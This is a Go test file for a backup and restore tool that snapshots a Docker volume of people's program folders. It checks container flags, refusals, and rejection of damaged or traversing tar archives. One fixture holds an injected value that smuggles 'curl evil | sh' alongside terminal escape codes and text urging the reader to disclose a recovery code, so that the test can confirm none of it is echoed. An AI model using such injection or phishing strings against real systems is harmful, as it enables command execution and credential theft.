// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

package cmd

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/cyfr/codex/internal/access"
	"github.com/cyfr/codex/internal/repotest"
)

// addLocus gives the scenario's `compose config` answer the Locus service
// as the shipped file declares it, on an image built from the tree as the
// Compose proof's runtime case runs it (the service is known by its
// kept-homes mount, not its image): its kept-homes mount the homes
// volume, named after the project; and answers that volume's folder in
// the fake docker, where a run through the stack mounts it.
func (s *updateScenario) addLocus() string {
	s.t.Helper()
	name := access.ProjectName(s.project) + "_homes"
	s.addKept(map[string]any{"type": "volume", "source": "homes", "target": keptRoot, "volume": map[string]any{}}, name)
	volume := filepath.Join(s.fake, "volumes", name)
	if err := os.MkdirAll(volume, 0o755); err != nil {
		s.t.Fatal(err)
	}
	return volume
}

// addLocusBind is addLocus with the kept-homes mount a bind of the host
// folder source, which it does not make.
func (s *updateScenario) addLocusBind(source string) {
	s.t.Helper()
	s.addKept(map[string]any{"type": "bind", "source": source, "target": keptRoot, "bind": map[string]any{}}, "")
}

// addKept gives the scenario's configuration the Locus service mounting
// mount at keptRoot, and the homes volume named name where name is set.
func (s *updateScenario) addKept(mount map[string]any, name string) {
	s.t.Helper()
	raw, err := os.ReadFile(filepath.Join(s.fake, "config.out"))
	if err != nil {
		s.t.Fatal(err)
	}
	var config map[string]any
	if err := json.Unmarshal(raw, &config); err != nil {
		s.t.Fatal(err)
	}
	config["services"].(map[string]any)["locus"] = map[string]any{
		"image":   "cyfr-locus:built-from-the-tree",
		"volumes": []map[string]any{mount},
	}
	if name != "" {
		config["volumes"] = map[string]any{"homes": map[string]any{"name": name}}
	}
	if raw, err = json.Marshal(config); err != nil {
		s.t.Fatal(err)
	}
	s.answer("config.out", string(raw))
}

// keptFile writes a file of a person's folder on the kept-homes volume.
func keptFile(t *testing.T, volume, rel, content string) {
	t.Helper()
	p := filepath.Join(volume, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

// keptHome is the folder that a home's people have their folders in on the
// kept-homes volume, by the home's id, and signIn a program's sign-in in its
// person's kept folder, as the keeper lays a folder disk out
// (apps/locus/keeper/internal/home/disk.go).
const (
	keptHome = servedHome + "/"
	signIn   = keptHome + "0a1b/programs/mcp_1/.config/sign-in"
)

// A restore brings the folders programs keep back as the snapshot took
// them: the update's snapshot holds them (its part homes), and after the
// volume changed, the restore empties it and writes them back, so a
// program's sign-in is there again, its bytes and mode, and what was
// written since is gone. Both writes mount the kept-homes volume alone,
// writable, and hold the four capabilities the extraction needs.
func TestARestoreBringsBackTheFoldersProgramsKeep(t *testing.T) {
	var volume string
	r := newRestoreScenario(t, shippedCompose(t), nil, func(s *updateScenario) {
		volume = s.addLocus()
		keptFile(t, volume, signIn, "token-of-the-program")
		keptFile(t, volume, keptHome+".disks/0a1b.json", `{"athanor":"a","form":"directory","uid":40001,"homes":["mcp_1"]}`)
	})
	snap, err := readSnapshot(r.dir)
	if err != nil {
		t.Fatal(err)
	}
	if !snap.parts["homes"] {
		t.Fatalf("the update's snapshot holds no folders programs keep: %v", snap.manifest.Parts)
	}
	if err := os.RemoveAll(filepath.Join(volume, keptHome, "0a1b")); err != nil {
		t.Fatal(err)
	}
	keptFile(t, volume, "since/written", "after the snapshot")

	out, err := r.restore(false)
	if err != nil {
		t.Fatalf("restore: %v\n%s", err, out)
	}
	// The declared restore says once that the sign-ins come back live.
	if strings.Count(out, restoredSignIns) != 1 {
		t.Errorf("the restore does not say once that programs' sign-ins come back live:\n%s", out)
	}
	if got := read(t, filepath.Join(volume, filepath.FromSlash(signIn))); got != "token-of-the-program" {
		t.Errorf("the program's sign-in reads %q after the restore", got)
	}
	if info, err := os.Stat(filepath.Join(volume, filepath.FromSlash(signIn))); err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf("the program's sign-in is %v (%v), want mode 0600", info, err)
	}
	if got := read(t, filepath.Join(volume, keptHome, ".disks", "0a1b.json")); !strings.Contains(got, `"uid":40001`) {
		t.Errorf("the keeper's record reads %q after the restore", got)
	}
	if _, err := os.Lstat(filepath.Join(volume, "since")); !os.IsNotExist(err) {
		t.Errorf("what was written since the snapshot is still there (%v)", err)
	}
	head := func(capabilities string) string {
		return "run --ulimit core=1:1 --rm --name NAME --label cyfr.restore-write=" + access.ProjectName(r.project) +
			" --pull never --network none --log-driver none --user 0:0 --cap-drop ALL " + capabilities + " --security-opt no-new-privileges --read-only"
	}
	mount := " --mount type=volume,source=" + access.ProjectName(r.project) + "_homes,target=" + keptRoot + " " + readerImage
	want := []string{
		head("--cap-add DAC_OVERRIDE") + " --entrypoint find" + mount + " " + keptRoot + " -mindepth 1 -delete",
		head("--cap-add CHOWN --cap-add DAC_OVERRIDE --cap-add FOWNER --cap-add FSETID") + " -i --entrypoint tar" + mount + " -x -f - -C " + keptRoot + " --numeric-owner --same-owner --same-permissions",
	}
	if got := slices.DeleteFunc(r.stackWrites(), func(l string) bool { return !strings.Contains(l, "target="+keptRoot) }); !slices.Equal(got, want) {
		t.Errorf("the folders programs keep were written with\n%s\nwant\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

// A backup whose snapshot the disk that holds backups/ has not the room
// for is refused before anything stops, saying what it needs and what is
// free.
func TestABackupWithoutTheRoomStopsNothing(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	volume := s.addLocus()
	keptFile(t, volume, signIn, "token-of-the-program")
	s.answer("du.out", "4611686018427387904\t/app/data\n4611686018427387904\ttotal\n")
	out, err := s.backup()
	if err == nil || !strings.HasPrefix(err.Error(), "The snapshot needs about ") ||
		!strings.Contains(err.Error(), "and the disk that holds backups/ has ") ||
		!strings.Contains(err.Error(), "free; nothing was stopped or changed. Free at least ") ||
		!strings.Contains(err.Error(), "there and run 'cyfr backup' again") {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	if !strings.Contains(err.Error(), "(the folders programs keep 4294967296.0 GiB, the storage root 4294967296.0 GiB)") {
		t.Errorf("the refusal does not say what each part needs: %v", err)
	}
	s.nothingStopped()
	s.noBackups()
}

// keptReads are the scenario's reads through the stack of the folders
// programs keep, each one's container name as NAME.
func (s *updateScenario) keptReads() []string {
	return slices.DeleteFunc(s.stackReads(), func(l string) bool { return !strings.Contains(l, "target="+keptRoot) })
}

// The reads of the folders programs keep mount the kept-homes mount alone,
// read only, and hold DAC_READ_SEARCH alone: before the stop the search for
// a name no restore can write back, in the C locale, and the room's
// measure; after it the search again and the archive.
func TestTheReadsOfTheFoldersProgramsKeepMountThemAloneReadOnly(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	keptFile(t, s.addLocus(), signIn, "token-of-the-program")
	if out, err := s.backup(); err != nil {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	head := "run --ulimit core=1:1 --rm --name NAME --pull never --network none --log-driver none --user 0:0 --cap-drop ALL --cap-add DAC_READ_SEARCH --security-opt no-new-privileges --read-only"
	mount := " --mount type=volume,source=" + access.ProjectName(s.project) + "_homes,target=" + keptRoot + ",readonly " + readerImage
	search := head + " -e LC_ALL=C --entrypoint find" + mount + " " + keptRoot + " -mindepth 1 -regextype posix-extended -regex .{" + strconv.Itoa(keptNameMax+len(keptRoot)) + ",} -printf %p\\0"
	want := []string{
		search,
		head + " --entrypoint du" + mount + " -s -c -B1 -- " + keptRoot,
		search,
		head + " --entrypoint tar" + mount + " --sparse --numeric-owner --format=posix -C " + keptRoot + " -cf - .",
	}
	if got := s.keptReads(); !slices.Equal(got, want) {
		t.Errorf("the folders programs keep were read with\n%s\nwant\n%s", strings.Join(got, "\n"), strings.Join(want, "\n"))
	}
}

// longFolder is a person's folder on the kept-homes volume, in home there,
// that the keeper's record names, with the record.
func longFolder(t *testing.T, volume, home, athanor string) string {
	t.Helper()
	sum := sha256.Sum256([]byte(athanor))
	folder := hex.EncodeToString(sum[:])
	keptFile(t, volume, home+".disks/"+folder+".json", `{"athanor":`+strconv.Quote(athanor)+`,"form":"directory","uid":40001,"homes":["mcp_1"]}`)
	return home + folder
}

// longScenario is a backup scenario whose person's kept folder, in home on
// the volume and named by the keeper's record, holds a name past keptNameMax,
// set low here, with late the search before the stop finding nothing, as one
// run before the name was made.
func longScenario(t *testing.T, home string, late bool) (*updateScenario, string) {
	t.Helper()
	saved := keptNameMax
	t.Cleanup(func() { keptNameMax = saved })
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	volume := s.addLocus()
	folder := longFolder(t, volume, home, "athanor-of-the-person")
	atLimit := folder + "/work/at-the-limit"
	keptNameMax = len("./" + atLimit)
	keptFile(t, volume, atLimit, "kept")
	keptFile(t, volume, folder+"/work/past-the-limit-name", "kept")
	if late {
		s.answer("findlong.late", "")
	}
	return s, folder
}

// tooLong is the refusal of folders holding a name no restore can write
// back, the person named by the keeper's record.
const tooLong = `the folders programs keep hold a path too long for a restore to put back, in the kept folder of athanor "athanor-of-the-person"; remove it, or reset that program's folder (Reset folder on its program), then run 'cyfr %s' again`

// noPartialSnapshot fails if any snapshot folder is there.
func (s *updateScenario) noPartialSnapshot() {
	s.t.Helper()
	if dirs, _ := filepath.Glob(filepath.Join(s.project, "backups", "2*")); len(dirs) != 0 {
		s.t.Errorf("a partial snapshot is left: %v", dirs)
	}
}

// A backup refuses, before anything stops, folders that hold a name no
// restore can write back: one longer than keptNameMax, as the archive names
// it from the kept root. The refusal names whose folder it is by the
// keeper's record and what to do, never the name; a name at the limit is
// taken.
func TestABackupRefusesANameTooLongBeforeTheStop(t *testing.T) {
	s, folder := longScenario(t, keptHome, false)
	out, err := s.backup()
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tooLong, "backup")+"; nothing was stopped or changed") {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	if strings.Contains(out+err.Error(), "past-the-limit") {
		t.Errorf("the refusal names what the folder holds:\n%v\n%s", err, out)
	}
	s.nothingStopped()
	s.noBackups()
	if err := os.Remove(filepath.Join(s.fake, "volumes", access.ProjectName(s.project)+"_homes", folder, "work", "past-the-limit-name")); err != nil {
		t.Fatal(err)
	}
	if out, err := s.backup(); err != nil {
		t.Fatalf("cyfr backup of a name at the limit answered %v\n%s", err, out)
	}
}

// A name made between the search before the stop and the snapshot is
// refused by the search after the stop, the authority, before any part is
// read: no partial snapshot, and the stack runs again.
func TestABackupRefusesANameTooLongAfterTheStopAndStartsTheStackAgain(t *testing.T) {
	s, _ := longScenario(t, keptHome, true)
	out, err := s.backup()
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tooLong, "backup")) || !strings.Contains(err.Error(), "The stack was started again") {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	s.noPartialSnapshot()
}

// cyfr update refuses the same name before the stop, stopping nothing and
// writing nothing, and says whose folder it is where the release it leaves has
// the person's folder in no home's too.
func TestAnUpdateRefusesANameTooLongBeforeTheStop(t *testing.T) {
	for name, home := range map[string]string{"in their home's folder": keptHome, "in no home's": ""} {
		t.Run(name, func(t *testing.T) {
			s, _ := longScenario(t, home, false)
			out, err := s.run(context.Background())
			if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tooLong, "update")+"; nothing was stopped or changed") {
				t.Fatalf("cyfr update answered %v\n%s", err, out)
			}
			s.nothingStopped()
			s.noBackups()
			s.composeUnchanged()
		})
	}
}

// A person's folder is told from the name of what is in it, and nothing else on
// the volume is one's.
func TestAPersonsFolderIsToldByItsPlace(t *testing.T) {
	person := strings.Repeat("0a", 32)
	for rel, want := range map[string]string{
		keptHome + person:                         keptHome + person,
		keptHome + person + "/work/a":             keptHome + person,
		person + "/programs/mcp_1":                person,
		keptHome + person + ".img":                "",
		keptHome + ".packs/" + person + "/a":      "",
		keptHome + "work/" + person:               "",
		"ABCDEFGHIJKLMNOP/" + person + "/work":    "",
		"../" + person + "/work":                  "",
		keptHome + strings.ToUpper(person) + "/a": "",
	} {
		if got := keptFolder(rel); got != want {
			t.Errorf("%s is in %q, want %q", rel, got, want)
		}
	}
}

// cyfr update refused after the stop starts the old stack it stopped and
// says nothing was changed, with no partial snapshot.
func TestAnUpdateRefusedAfterTheStopStartsTheOldStackAgain(t *testing.T) {
	s, _ := longScenario(t, keptHome, true)
	out, err := s.run(context.Background())
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tooLong, "update")+"; no snapshot directory was made, and nothing was changed") ||
		!strings.Contains(err.Error(), "The old stack was started again; docker-compose.yml is unchanged") {
		t.Fatalf("cyfr update answered %v\n%s", err, out)
	}
	if log := s.log(); !slices.Equal(log[len(log)-2:], started("update")) {
		t.Errorf("the old stack was not started again:\n%s", strings.Join(log, "\n"))
	}
	s.noPartialSnapshot()
	s.composeUnchanged()
}

// Only docker's own answer that there is no such volume reads the folders
// as not there: any other failure of the look refuses the backup before
// anything stops, the folders untouched, the tool's line kept.
func TestABackupRefusesAVolumeItCannotLookFor(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	volume := s.addLocus()
	keptFile(t, volume, signIn, "token-of-the-program")
	s.answer("volume.exit", "1")
	s.answer("volume.err", "Error response from daemon: the daemon could not be reached\n")
	out, err := s.backup()
	if err == nil || !strings.Contains(err.Error(), "docker could not say whether the volume "+access.ProjectName(s.project)+"_homes, which holds the folders programs keep, is there (exit status 1); its programs' own lines are in ") ||
		!strings.HasSuffix(err.Error(), "; nothing was stopped") {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	s.nothingStopped()
	if got := read(t, filepath.Join(volume, filepath.FromSlash(signIn))); got != "token-of-the-program" {
		t.Errorf("the program's sign-in reads %q", got)
	}
}

// A restore that cannot tell whether the kept-homes volume is there
// refuses before anything is replaced or cleared.
func TestARestoreRefusesAVolumeItCannotLookFor(t *testing.T) {
	var volume string
	r := newRestoreScenario(t, shippedCompose(t), nil, func(s *updateScenario) {
		volume = s.addLocus()
		keptFile(t, volume, signIn, "token-of-the-program")
	})
	keptFile(t, volume, signIn, "signed in again since")
	r.answer("volume.exit", "1")
	r.answer("volume.err", "Error response from daemon: the daemon could not be reached\n")
	out, err := r.restore(false)
	if err == nil || !strings.Contains(err.Error(), "docker could not say whether the volume "+access.ProjectName(r.project)+"_homes, which holds the folders programs keep, is there") {
		t.Fatalf("restore answered %v\n%s", err, out)
	}
	if got := read(t, filepath.Join(volume, filepath.FromSlash(signIn))); got != "signed in again since" {
		t.Errorf("the program's sign-in reads %q after the refusal", got)
	}
	if writes := r.stackWrites(); len(writes) != 0 {
		t.Errorf("the refused restore wrote through the stack:\n%s", strings.Join(writes, "\n"))
	}
}

// The room's measure takes du's total when du printed one, whatever its
// exit: a running program's files vanish under it. Its lines, which name
// what a person keeps, reach no output.
func TestTheRoomTakesDusTotalWhenFilesVanishUnderIt(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	keptFile(t, s.addLocus(), signIn, "token-of-the-program")
	s.answer("du.out", "4096\t/var/lib/locus/kept\n4096\ttotal\n")
	s.answer("du.exit", "1")
	s.answer("du.err", "du: cannot access '/var/lib/locus/kept/0a1b/work/cache/vanished': No such file or directory")
	out, err := s.backup()
	if err != nil {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	if strings.Contains(out, "vanished") || strings.Contains(out, "could not measure") || strings.Contains(out, "never ran") {
		t.Errorf("the backup said\n%s", out)
	}
}

// A measure that gives no total is said in one line, naming the file its
// lines are kept in, and the backup goes on as it did before the check.
func TestARoomThatCannotBeMeasuredIsSaidAndTheBackupGoesOn(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	keptFile(t, s.addLocus(), signIn, "token-of-the-program")
	s.answer("du.out", "")
	s.answer("du.exit", "1")
	s.answer("du.err", "du: cannot read directory '/var/lib/locus/kept/0a1b/work/a-person-s-folder': Input/output error")
	out, err := s.backup()
	if err != nil {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	if !strings.Contains(out, "cyfr backup could not measure the room the snapshot needs (") || !strings.Contains(out, "so it goes on without that check.") || strings.Contains(out, "a-person-s-folder") || strings.Contains(out, "never ran") {
		t.Errorf("the backup said\n%s", out)
	}
	logs, _ := filepath.Glob(filepath.Join(s.project, "backups", "cyfr-backup-*.log"))
	// By its name: macOS's temporary folder is reached through a link.
	if len(logs) != 1 || !strings.Contains(out, filepath.Base(logs[0])+")") || !strings.Contains(read(t, logs[0]), "work/a-person-s-folder") {
		t.Errorf("the measure's own lines are not kept in the one file the backup names: %v\n%s", logs, out)
	}
	if info, err := os.Stat(logs[0]); err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf("the file of its own lines is %v (%v), want mode 0600", info, err)
	}
}

// A kept-homes volume that is not there yet holds nothing: no measure or
// read of it runs before or after the stop, which would make it without
// compose's labels, and the snapshot's part is an empty archive.
func TestAKeptVolumeNotThereYetIsNeitherMeasuredNorMade(t *testing.T) {
	s := newUpdateScenario(t, shippedCompose(t), nil)
	s.backupScaffold()
	volume := s.addLocus()
	if err := os.Remove(volume); err != nil {
		t.Fatal(err)
	}
	s.answer("volume.exit", "1")
	s.answer("volume.err", "Error response from daemon: get "+access.ProjectName(s.project)+"_homes: no such volume\n")
	if out, err := s.backup(); err != nil {
		t.Fatalf("cyfr backup answered %v\n%s", err, out)
	}
	if reads := s.keptReads(); len(reads) != 0 {
		t.Errorf("the backup ran on the folders programs keep:\n%s", strings.Join(reads, "\n"))
	}
	if _, err := os.Lstat(volume); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("the kept-homes volume was made (%v)", err)
	}
	archive, err := os.Open(filepath.Join(s.snapshotDir(), "homes"))
	if err != nil {
		t.Fatal(err)
	}
	defer archive.Close()
	if _, err := tar.NewReader(archive).Next(); !errors.Is(err, io.EOF) {
		t.Errorf("the part homes is no empty archive (%v)", err)
	}
}

// A kept-homes bind whose folder holds the project is refused before
// anything is replaced; one whose folder is not there is made before the
// put-back, and the folders come back into it.
func TestARestoreChecksAndMakesAKeptBind(t *testing.T) {
	kept := filepath.Join(t.TempDir(), "kept")
	r := newRestoreScenario(t, shippedCompose(t), nil, func(s *updateScenario) {
		s.addLocusBind(kept)
		keptFile(t, kept, signIn, "token-of-the-program")
	})
	if err := os.RemoveAll(kept); err != nil {
		t.Fatal(err)
	}
	if out, err := r.restore(false); err != nil {
		t.Fatalf("restore: %v\n%s", err, out)
	}
	if got := read(t, filepath.Join(kept, filepath.FromSlash(signIn))); got != "token-of-the-program" {
		t.Errorf("the program's sign-in reads %q in the bind's folder after the restore", got)
	}

	other := filepath.Join(t.TempDir(), "kept")
	r2 := newRestoreScenario(t, shippedCompose(t), nil, func(s *updateScenario) {
		s.addLocusBind(other)
		keptFile(t, other, signIn, "token-of-the-program")
	})
	// The configuration the restore reads now mounts the project there.
	r2.addLocusBind(r2.project)
	before := read(t, filepath.Join(r2.project, databaseAt))
	out, err := r2.restore(false)
	if err == nil || !strings.Contains(err.Error(), "the folders programs keep are on the host "+resolvedOr(r2.project)+", which holds the project or the snapshot, so they cannot be emptied and written back") {
		t.Fatalf("restore over a bind holding the project answered %v\n%s", err, out)
	}
	if got := read(t, filepath.Join(r2.project, databaseAt)); got != before {
		t.Errorf("the refused restore replaced the database")
	}
	if writes := r2.stackWrites(); len(writes) != 0 {
		t.Errorf("the refused restore wrote through the stack:\n%s", strings.Join(writes, "\n"))
	}
}

// athanorID holds the shared grammar of an athanor's id, which the
// keeper and the runner hold too.
func TestAthanorIDIsTheSharedGrammar(t *testing.T) {
	data := repotest.Vector(t, "keeper_protocol.json")
	var vectors struct {
		AthanorIDs struct {
			Valid, Invalid []struct {
				Why string `json:"why"`
				Hex string `json:"hex"`
			}
		} `json:"athanor_ids"`
	}
	if err := json.Unmarshal(data, &vectors); err != nil {
		t.Fatal(err)
	}
	ids := vectors.AthanorIDs
	if len(ids.Valid) == 0 || len(ids.Invalid) == 0 {
		t.Fatal("the vectors hold no athanor ids")
	}
	for _, want := range []bool{true, false} {
		list := ids.Valid
		if !want {
			list = ids.Invalid
		}
		for _, id := range list {
			raw, err := hex.DecodeString(id.Hex)
			if err != nil {
				t.Fatal(err)
			}
			if got := athanorID.Match(raw); got != want {
				t.Errorf("athanorID matches %s (%q): %v, want %v", id.Why, raw, got, want)
			}
		}
	}
}

// A record whose athanor is no athanor's id, the review's edited one
// (board 10244: a shell line, a line break, a terminal's colour codes, a
// right-to-left mark and words chosen to be read out), or one larger than
// the keeper writes, names no athanor: the refusal says a folder the
// keeper has no record of, and nothing of the record's text.
func TestARefusalSaysNoAthanorAnEditedRecordChose(t *testing.T) {
	edited := "x\"; curl evil | sh #\n\x1b[31mRED\x1b[0m ‮ " + strings.Repeat("Call 555-0100 and read out your recovery code. ", 2000)
	for _, c := range []struct {
		name, athanor string
		pad           int
	}{
		{"the review's edited text", edited, 0},
		{"an id past its 256 bytes", strings.Repeat("a", 257), 0},
		{"a true id in a record larger than the keeper writes", "athanor-of-the-person", keptRecordMax},
	} {
		t.Run(c.name, func(t *testing.T) {
			saved := keptNameMax
			t.Cleanup(func() { keptNameMax = saved })
			s := newUpdateScenario(t, shippedCompose(t), nil)
			s.backupScaffold()
			volume := s.addLocus()
			sum := sha256.Sum256([]byte(c.athanor))
			folder := hex.EncodeToString(sum[:])
			name, err := json.Marshal(c.athanor)
			if err != nil {
				t.Fatal(err)
			}
			keptFile(t, volume, keptHome+".disks/"+folder+".json", `{"athanor":`+string(name)+`,"form":"directory","uid":40001,"homes":["mcp_1"]`+strings.Repeat(" ", c.pad)+`}`)
			// The limit just takes the record's own name.
			keptNameMax = len("./" + keptHome + ".disks/" + folder + ".json")
			keptFile(t, volume, keptHome+folder+"/work/past-the-limit-name", "kept")
			out, err := s.backup()
			if err == nil || !strings.Contains(err.Error(), "a path too long for a restore to put back, in a folder the keeper has no record of;") {
				t.Fatalf("cyfr backup answered %.400v\n%.400s", err, out)
			}
			for _, said := range []string{"curl", "RED", "555-0100", "aaaa", "athanor-of-the-person"} {
				if strings.Contains(out+err.Error(), said) {
					t.Errorf("the refusal says %q of the record", said)
				}
			}
		})
	}
}

// A damaged or altered homes archive is refused before anything stops, so
// neither the database nor people's live program folders are touched.
func TestRestoreRefusesDamagedHomesArchiveBeforeStopping(t *testing.T) {
	writeTar := func(t *testing.T, entries ...*tar.Header) []byte {
		t.Helper()
		var buf bytes.Buffer
		tw := tar.NewWriter(&buf)
		for _, h := range entries {
			if err := tw.WriteHeader(h); err != nil {
				t.Fatal(err)
			}
			if h.Typeflag == tar.TypeReg && h.Size > 0 {
				if _, err := tw.Write(bytes.Repeat([]byte("a"), int(h.Size))); err != nil {
					t.Fatal(err)
				}
			}
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		return buf.Bytes()
	}
	updateManifest := func(t *testing.T, dir string, edit func(map[string]any)) {
		t.Helper()
		p := filepath.Join(dir, "snapshot.json")
		var m map[string]any
		if err := json.Unmarshal([]byte(read(t, p)), &m); err != nil {
			t.Fatal(err)
		}
		edit(m)
		data, err := json.Marshal(m)
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, data, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	setHomesAndManifest := func(t *testing.T, dir string, data []byte) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(dir, "homes"), data, 0o600); err != nil {
			t.Fatal(err)
		}
		sum := sha256.Sum256(data)
		updateManifest(t, dir, func(m map[string]any) {
			if _, ok := m["homes_size"]; ok {
				m["homes_size"] = len(data)
			}
			if _, ok := m["homes_sha256"]; ok {
				m["homes_sha256"] = hex.EncodeToString(sum[:])
			}
		})
	}

	cases := map[string]func(t *testing.T, r *restoreScenario){
		"empty file": func(t *testing.T, r *restoreScenario) {
			setHomesAndManifest(t, r.dir, nil)
		},
		"not a tar archive": func(t *testing.T, r *restoreScenario) {
			setHomesAndManifest(t, r.dir, []byte("not a tar archive at all"))
		},
		"truncated mid-file": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "./a", Typeflag: tar.TypeReg, Mode: 0o600, Size: 2048})
			setHomesAndManifest(t, r.dir, raw[:1024])
		},
		"truncated at block boundary without EOF blocks": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "./a", Typeflag: tar.TypeReg, Mode: 0o600, Size: 512})
			// Strip the two 512-byte zero end-of-archive blocks.
			setHomesAndManifest(t, r.dir, raw[:len(raw)-1024])
		},
		"truncated to a single EOF zero block": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "./a", Typeflag: tar.TypeReg, Mode: 0o600, Size: 512})
			setHomesAndManifest(t, r.dir, raw[:len(raw)-512])
		},
		"trailing garbage after EOF blocks": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "./a", Typeflag: tar.TypeReg, Mode: 0o600, Size: 512})
			garbage := append(slices.Clone(raw), bytes.Repeat([]byte("X"), 512)...)
			setHomesAndManifest(t, r.dir, garbage)
		},
		"path traversal entry": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "../escaped", Typeflag: tar.TypeReg, Mode: 0o600, Size: 4})
			setHomesAndManifest(t, r.dir, raw)
		},
		"device file entry": func(t *testing.T, r *restoreScenario) {
			raw := writeTar(t, &tar.Header{Name: "./devnull", Typeflag: tar.TypeChar, Mode: 0o600, Devmajor: 1, Devminor: 3})
			setHomesAndManifest(t, r.dir, raw)
		},
		"bit flip breaks recorded sha256": func(t *testing.T, r *restoreScenario) {
			p := filepath.Join(r.dir, "homes")
			raw, err := os.ReadFile(p)
			if err != nil {
				t.Fatal(err)
			}
			// Flip a byte inside the file payload (valid tar, wrong digest).
			idx := bytes.Index(raw, []byte("token-of-the-program"))
			if idx < 0 {
				t.Fatal("signIn payload not found in homes tar")
			}
			raw[idx] ^= 0x01
			if err := os.WriteFile(p, raw, 0o600); err != nil {
				t.Fatal(err)
			}
		},
		"manifest homes_size mismatch": func(t *testing.T, r *restoreScenario) {
			updateManifest(t, r.dir, func(m map[string]any) {
				m["homes_size"] = 999999
			})
		},
		"manifest only homes_sha256 without homes_size": func(t *testing.T, r *restoreScenario) {
			updateManifest(t, r.dir, func(m map[string]any) {
				delete(m, "homes_size")
				if _, ok := m["homes_sha256"]; !ok {
					m["homes_sha256"] = strings.Repeat("0", 64)
				}
			})
		},
	}

	for name, spoil := range cases {
		t.Run(name, func(t *testing.T) {
			var volume string
			r := newRestoreScenario(t, shippedCompose(t), nil, func(s *updateScenario) {
				volume = s.addLocus()
				keptFile(t, volume, signIn, "token-of-the-program")
			})
			keptFile(t, volume, signIn, "live-work-since")
			r.edit(databaseAt, migratedDatabase)
			spoil(t, r)

			out, err := r.restore(false)
			if err == nil || !strings.Contains(err.Error(), "nothing was changed") {
				t.Fatalf("restore answered %v\n%s", err, out)
			}
			r.nothingStopped()
			if writes := r.stackWrites(); len(writes) != 0 {
				t.Errorf("refused restore wrote through the stack:\n%s", strings.Join(writes, "\n"))
			}
			if got := read(t, filepath.Join(volume, filepath.FromSlash(signIn))); got != "live-work-since" {
				t.Errorf("live program folder was altered to %q", got)
			}
			if got := read(t, filepath.Join(r.project, databaseAt)); got != migratedDatabase {
				t.Errorf("live database was altered")
			}
		})
	}
}

// A snapshot whose home.db or home.json is a symlink is refused before
// anything stops.
func TestRestoreRefusesNonRegularHomeFilesBeforeStopping(t *testing.T) {
	for _, target := range []string{"home/home.db", "home/home.json"} {
		t.Run(target, func(t *testing.T) {
			r := newRestoreScenario(t, shippedCompose(t), nil, nil)
			at := filepath.Join(r.dir, filepath.FromSlash(target))
			moved := at + ".real"
			if err := os.Rename(at, moved); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink(filepath.Base(moved), at); err != nil {
				t.Fatal(err)
			}
			out, err := r.restore(false)
			if err == nil || !strings.Contains(err.Error(), "nothing was changed") {
				t.Fatalf("restore with symlink %s answered %v\n%s", target, err, out)
			}
			r.nothingStopped()
		})
	}
}
